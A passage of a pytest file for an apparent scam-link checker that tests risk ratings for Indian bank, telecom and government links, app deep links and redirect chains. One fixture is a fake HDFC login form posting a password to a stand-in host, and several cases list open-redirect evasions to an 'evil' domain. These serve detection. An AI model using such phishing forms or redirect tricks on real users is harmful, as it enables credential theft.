    page = '<title>HDFC Bank NetBanking</title><form action="https://collect.evil.top/x"><input type=password></form>'
    assert _check(page, age=20, ai=TwoModels(0.0, CALLS_IT_FAKE)).risk_level == "high"
    new = _check(SHOP, age=20, ai=TwoModels(0.0, CALLS_IT_FAKE))
    assert new.risk_level == "medium" and new.verdict_title == "This website is very new" and "20 days old" in new.plain_summary


def test_a_search_hit_does_not_count_when_the_decision_model_disagrees(monkeypatch: pytest.MonkeyPatch) -> None:
    post = {"source": "Reddit", "title": "Is it a scam? No, it is genuine", "url": "https://www.reddit.com/r/india/1"}
    hit = {"reports": [post], "mentions": [{"found_on": "reddit.com", "title": post["title"], "text": ""}], "same_name": []}
    monkeypatch.setattr(Lookups, "web_research", lambda self, domain, **_: hit)
    assert _check(SHOP, age=200, ai=TwoModels(None)).risk_level == "medium"
    fine = _check(SHOP, age=200, ai=TwoModels(0.1))
    assert fine.risk_level == "low" and fine.web_reports[0]["source"] == "Reddit"  # still linked, so people can judge
    assert "People have posted" not in _check(SHOP, age=20, ai=TwoModels(0.1)).verdict_title


def test_decision_model_gets_the_page_without_phone_numbers_and_is_not_asked_about_known_websites() -> None:
    ai = TwoModels(0.2)
    _check(SHOP, age=200, ai=ai)
    [evidence] = ai.evidence
    assert "Trial pack" in evidence["page_text"] and "9876543210" not in json.dumps(evidence)
    known = TwoModels(0.99)
    assert _check(SHOP, start="https://www.hdfcbank.com/offers", ai=known).risk_level == "low" and not known.evidence


@pytest.mark.parametrize(
    "site", ["https://i.airtel.in/FreeData1GB", "https://crcf.sbi.co.in/ccf/home/GetFeedback", "https://myaadhaar.uidai.gov.in/"]
)
@pytest.mark.parametrize("page", ["", "<title>Claim</title><p>Claim your free data in the app.</p>"])
def test_the_real_website_of_a_company_or_office_is_not_called_a_copy_of_itself(site: str, page: str) -> None:
    calls_it_a_copy = {**CALLS_IT_FAKE, "warning_signs": ["lookalike_address"], "impersonated_brand": "Airtel / SBI / Aadhaar"}
    result = _check(page, start=site, age=8000, cues=["reward", "urgency"], ai=TwoModels(None, calls_it_a_copy))
    assert result.risk_level == "low" and "Fake" not in result.verdict_title


@pytest.mark.parametrize(
    ("start", "end", "brand"),
    [
        ("https://www.onlinesbi.sbi", "https://onlinesbi.sbi.bank.in/", "State Bank of India"),
        ("https://netbanking.hdfcbank.com/netbanking/", "https://now.hdfc.bank.in/", "HDFC Bank"),
        ("https://bit.ly/ViRchg", "https://www.myvi.in/recharge", "Vodafone Idea"),
    ],
)
def test_a_real_login_page_is_never_called_a_fake_of_itself(start: str, end: str, brand: str) -> None:
    signs = ["lookalike_address", "poses_as_organisation", "asks_for_otp_pin_or_card", "asks_for_payment", "promises_money"]
    chat = {**CALLS_IT_FAKE, "verdict_title": "Phishing page", "impersonated_brand": brand, "warning_signs": signs}
    page = f"<title>{brand}</title><p>Log in with your OTP.</p><input type=password><input name=otp><input name=mpin>"
    result = _check(page, start=start, end=end, age=8000, cues=["reward", "threat"], ai=TwoModels(None, chat))
    assert result.risk_level == "low" and "Phishing" not in result.verdict_title


def test_a_betting_page_planted_on_a_government_website_is_still_caught() -> None:
    chat = {**CALLS_IT_FAKE, "warning_signs": ["trading_betting_or_loan_site"]}
    page = "<title>Satta king</title><p>Bet now and win today.</p>"
    assert _check(page, start="https://old-dept.gov.in/satta", age=5000, ai=TwoModels(None, chat)).risk_level == "high"


def test_a_link_counts_as_real_only_once_it_was_opened_and_ended_there() -> None:
    page = "<title>Airtel</title><p>Recharge.</p>"
    assert _check(page, start="https://bit.ly/3abc", end="https://i.airtel.in/x", age=8000).ends_on_real_site
    assert not _check(page, start="https://www.google.com/url?q=x", end="https://free-data.top/", age=8000).ends_on_real_site
    assert not _check(page, start="https://i.airtel.in/x", end="https://wa.me/919999999999", age=8000).ends_on_real_site
    unopened = analyze_link_in_sandbox(
        "https://i.airtel.in/x", lookup_service=Lookups(8000), allow_live_passive=False, use_cache=False,  # type: ignore[arg-type]
    )
    assert not unopened.ends_on_real_site


def _follow(*stops: str, reachable: bool = False) -> Any:
    result = {
        "executed": True, "reachable": reachable, "status_code": 200 if reachable else 307, "final_url": stops[-1],
        "redirect_chain": [{"hop": n, "url": url} for n, url in enumerate(stops)], "signals": {"page_title": "Win a prize"},
    }
    return analyze_link_in_sandbox(
        stops[0], lookup_service=Lookups(8000), active_sandbox=True, active_runner=lambda *_, **__: result,  # type: ignore[arg-type]
        allow_live_passive=False, message_context_cues=["reward", "urgency"], use_cache=False,
    )


APP = "https://gh0hi.app.link/6CWW?_p=c41d"


@pytest.mark.parametrize(
    "stops",
    [
        ("https://i.airtel.in/rech_now", APP, "intent://recharge_home?x=1"),
        ("https://i.airtel.in/5G", APP, "https://play.google.com/store/apps/details?id=com.myairtelapp"),
    ],
)
def test_a_companys_own_link_into_its_app_is_not_suspicious(stops: tuple[str, ...]) -> None:
    result = _follow(*stops, reachable=stops[-1].startswith("https"))
    assert result.risk_level == "low" and result.ends_on_real_site and "own app" in result.page_note
    assert result.page_title is None and not result.page_unread


@pytest.mark.parametrize(
    "stops",
    [
        (APP, "intent://pay?x=1"),  # anybody can make an app link
        ("https://airtel-rewards.top/x", APP, "intent://pay?x=1"),
        ("https://bit.ly/3abc", APP, "https://play.google.com/store/apps/details?id=com.fake"),
        ("https://i.airtel.in/go", APP, "https://free-data.top/claim"),  # goes on to some other website
        ("https://www.airtel.in/out?url=https://evil.app.link/x", "https://evil.app.link/x", "intent://pay?x=1"),
        ("https://www.airtel.in/out?to=evil.app.link/x", "https://evil.app.link/x", "intent://pay?x=1"),
        ("https://www.airtel.in/out?u=https%253A%252F%252Fevil.app.link", "https://evil.app.link/x", "intent://pay?x=1"),
        ("https://www.airtel.in/go/evil.app.link/x", "https://evil.app.link/x", "intent://pay?x=1"),
        ("https://wa.me/919999999999", APP, "intent://pay?x=1"),
    ],
)
def test_other_links_into_an_app_get_no_trust_from_it(stops: tuple[str, ...]) -> None:
    result = _follow(*stops, reachable=stops[-1].startswith("https"))
    assert not result.ends_on_real_site and (result.risk_level != "low" or result.page_unread)


def test_only_the_real_website_gets_that_trust() -> None:
    for copy in ("https://airtel.in.free-data.top/claim", "https://sbi.co.in.kyc.example-pay.com/"):
        result = _check("<title>Claim</title><p>Claim now.</p>", start=copy, age=200, cues=["reward"])
        assert result.risk_level != "low" and any("nesting" in flag for flag in result.red_flags)
    # Anybody can write to you from these, so the wording of the message still counts
    assert _check("<title>Chat</title><p>Chat</p>", start="https://wa.me/919999999999", cues=["reward"]).risk_level == "medium"


def test_the_decision_model_is_told_when_a_link_goes_to_the_real_website(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    told: dict[str, bool] = {}
    real = "is_the_real_website_of_a_known_organisation"
    monkeypatch.setattr(
        "app.decide._ask", lambda question, state, client: told.update({w["website"]: w[real] for w in state["websites_in_message"]})
    )
    client = TestClient(_app(tmp_path, LinkAI(tmp_path)))
    _send(client, "Claim it now https://i.airtel.in/x or https://airtel-in.top/x or https://wa.me/919999999999")
    assert told == {"i[.]airtel[.]in": True, "airtel-in[.]top": False, "wa[.]me": False}


class LinkAI(StubSarvam):
    """Finds nothing in the wording, and answers when it is asked about a link."""

    def chat_completion(self, messages: list[dict[str, str]], **options: Any) -> dict[str, Any]:  # type: ignore[override]
        if "UNTRUSTED_LINK_EVIDENCE" in messages[1]["content"]:
            return {"content": json.dumps({**CALLS_IT_FAKE, "risk_level": "low", "warning_signs": []})}
        return super().chat_completion(messages, **options)


def test_the_decision_model_is_not_asked_once_the_daily_budget_is_used_up(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    asked: list[str] = []
    monkeypatch.setattr("app.service.scam_probability", lambda text, links, client: asked.append(text) or 0.5)
    client = TestClient(_app(tmp_path, LinkAI(tmp_path), daily_server_cap=2))
    rid = _send(client, "Look at this shop https://meadow-milk.in/offers").json()["record"]["id"]
    for _ in range(4):
        client.post(f"/api/messages/{rid}/analyze-links", json={"force_refresh": True}, headers=GUEST)
    assert len(asked) == 2  # the first check, and one more before the budget ran out


def test_the_message_is_judged_again_after_its_links_are_checked_again(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    answers = [0.4, 0.97, None]
    monkeypatch.setattr("app.service.scam_probability", lambda text, links, client: answers.pop(0))
    client = TestClient(_app(tmp_path, LinkAI(tmp_path)))
    rid = _send(client, "Look at this shop https://meadow-milk.in/offers").json()["record"]["id"]
    again = lambda: client.post(f"/api/messages/{rid}/analyze-links", json={"force_refresh": True}, headers=GUEST).json()  # noqa: E731
    saved = lambda: client.get(f"/api/messages/{rid}", headers=GUEST).json()["ai_opinion"]  # noqa: E731
    assert saved() is None
    assert again()["ai_opinion"] == "scam" and saved() == "scam"
    assert again()["ai_opinion"] == "scam" and saved() == "scam"  # no answer keeps the earlier one


@pytest.mark.skipif(sys.platform != "linux", reason="the limits only exist on Linux")
def test_the_locked_down_opener_has_enough_memory_to_open_a_page() -> None:
    script = (
        "import app.sandbox_worker as w; w.apply_process_rlimits(); import http.client, ssl;"
        "contexts = [ssl.create_default_context() for _ in range(3)]; page = bytearray(24 * 1024 * 1024); print(len(page))"
    )
    done = subprocess.run([sys.executable, "-c", script], capture_output=True, text=True, timeout=30)
    assert done.returncode == 0 and done.stdout.strip() == str(24 * 1024 * 1024), done.stderr
